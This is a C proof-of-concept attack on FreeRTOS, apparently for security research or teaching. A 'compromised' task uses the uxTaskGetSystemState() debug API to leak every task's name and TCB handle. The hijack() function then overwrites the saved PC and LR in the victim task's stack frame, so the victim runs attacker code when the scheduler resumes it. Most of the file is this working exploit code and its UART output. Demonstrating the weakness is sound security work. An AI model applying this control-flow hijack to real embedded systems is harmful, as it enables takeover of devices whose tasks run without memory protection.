/*
 * System State Leak - task-list disclosure and control-flow hijack in FreeRTOS.
 *
 * A compromised task (Task2) uses the documented debug API uxTaskGetSystemState()
 * to leak the whole task table: every task's name and its handle. A handle is a
 * pointer to that task's Task Control Block (TCB), so the leak hands the attacker
 * the address of the victim's TCB. Using that address, the attacker reaches the
 * victim's saved processor context on its stack and overwrites the saved return
 * address (PC), so the next time the scheduler resumes the victim it runs the
 * attacker's function instead.
 *
 * No memory-corruption bug is used: a legitimate debug API plus the absence of an
 * MPU are enough to break both confidentiality (the task table is exposed) and
 * integrity (the victim's control flow is hijacked).
 */

#include "FreeRTOS.h"
#include "task.h"

#include <string.h>

#include "uart.h"

#define VICTIM_PRIORITY      ( tskIDLE_PRIORITY + 2 )
#define ATTACKER_PRIORITY    ( tskIDLE_PRIORITY + 1 )   /* lower: runs while the victim sleeps */


/* The code the hijacked victim ends up running. */
void print_attack(void)
{
    for (;;)
    {
        UART_printf("    >>> [HIJACKED] Task1 is now running attacker code!\n");
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

/* A task handle is a pointer to its TCB, whose first field is the saved stack
 * pointer. On Cortex-M the saved PC is at index 14 of that frame (LR at 13).
 * Overwriting them redirects the victim when the scheduler next restores it. */
static void hijack(TaskHandle_t victim)
{
    StackType_t **pTopOfStack = (StackType_t **) victim;
    StackType_t  *sp          = *pTopOfStack;

    sp[14] = (StackType_t) print_attack;   /* saved PC */
    sp[13] = (StackType_t) print_attack;   /* saved LR */
}

/* THE ATTACK: leak every task via uxTaskGetSystemState(), then hijack Task1. */
void run_attack(void)
{
    UART_printf("\n[Attacker] leaking the task list via uxTaskGetSystemState()...\n");

    UBaseType_t total = uxTaskGetNumberOfTasks();
    TaskStatus_t *tasks = pvPortMalloc(total * sizeof(TaskStatus_t));
    if (tasks == NULL)
    {
        return;
    }

    UBaseType_t count = uxTaskGetSystemState(tasks, total, NULL);

    for (UBaseType_t i = 0; i < count; i++)
    {
        UART_printf("   ");
        UART_printf(tasks[i].pcTaskName);
        UART_printf("  handle=");
        UART_print_hex((uint32_t) tasks[i].xHandle);
        UART_printf("\n");
    }

    for (UBaseType_t i = 0; i < count; i++)
    {
        if (strcmp(tasks[i].pcTaskName, "Task1") == 0)
        {
            UART_printf("[Attacker] found Task1 in the leak - hijacking it...\n");
            hijack(tasks[i].xHandle);
            break;
        }
    }

    vPortFree(tasks);
}


/* THE VICTIM - Task1: keeps a secret on its own stack and prints it once a second. */
void vTaskFunction(void *pvParameters)
{
    (void) pvParameters;

    char secret[16] = "TOP-SECRET-KEY";   /* lives on Task1's own stack */

    for (;;)
    {
        UART_printf("[Task1 victim] alive - secret: ");
        UART_printf(secret);
        UART_printf("\n");
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}


/* THE ATTACKER - Task2: waits, then leaks the task list and hijacks the victim. */
void vTaskFunction_2(void *pvParameters)
{
    (void) pvParameters;

    vTaskDelay(pdMS_TO_TICKS(2000));   /* let Task1 run and print its secret first */

    run_attack();                      /* leak + hijack, once */

    for (;;)
    {
        vTaskDelay(pdMS_TO_TICKS(3000));
    }
}


/* A few ordinary background tasks, so the leaked task table looks like a real
 * system. They do no special work; the point is that the attacker's leak
 * discovers every one of them, even the ones that produce no visible output. */
void sensor_task(void *pvParameters) { (void) pvParameters; for ( ;; ) vTaskDelay(pdMS_TO_TICKS(700));  }
void logger_task(void *pvParameters) { (void) pvParameters; for ( ;; ) vTaskDelay(pdMS_TO_TICKS(1100)); }
void crypto_task(void *pvParameters) { (void) pvParameters; for ( ;; ) vTaskDelay(pdMS_TO_TICKS(1300)); }


int main(int argc, char **argv)
{
    (void) argc;
    (void) argv;

    UART_init();
    UART_printf("=== System State Leak: leak the task list, then hijack Task1 ===\n");

    xTaskCreate(vTaskFunction,   "Task1", configMINIMAL_STACK_SIZE,     NULL, VICTIM_PRIORITY,   NULL);
    xTaskCreate(vTaskFunction_2, "Task2", configMINIMAL_STACK_SIZE * 2, NULL, ATTACKER_PRIORITY, NULL);

    /* extra normal tasks, so the leaked task list looks like a real system */
    xTaskCreate(sensor_task, "Sensor", configMINIMAL_STACK_SIZE, NULL, tskIDLE_PRIORITY + 2, NULL);
    xTaskCreate(logger_task, "Logger", configMINIMAL_STACK_SIZE, NULL, tskIDLE_PRIORITY + 2, NULL);
    xTaskCreate(crypto_task, "Crypto", configMINIMAL_STACK_SIZE, NULL, tskIDLE_PRIORITY + 3, NULL);

    vTaskStartScheduler();

    for ( ;; );   /* the scheduler never returns */
}
